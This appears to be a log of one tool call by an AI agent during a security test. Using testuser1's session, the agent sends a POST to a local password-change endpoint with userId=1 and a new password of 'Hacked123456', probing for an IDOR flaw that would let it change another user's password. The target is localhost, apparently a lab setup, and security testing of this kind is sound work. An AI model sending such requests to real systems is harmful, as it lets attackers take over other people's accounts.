# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 用testuser1会话与正确旧密码但userId=1测试越权改密","directly_call_identifier":"idor_probe_userid_1","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: PHPSESSID=05hfu50a6db14d8dtva2ribfcv","method":"POST","post-params":"oldPassword=NewTest123456\u0026newPassword=Hacked123456\u0026confirmPassword=Hacked123456\u0026userId=1","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32857/api/change_password.php"},"identifier":"idor_probe_userid_1","next_movements":[{"content":"验证userId参数越权修改非当前用户密码","id":"verify_idor_userid","op":"add"}],"server_name":""}
```

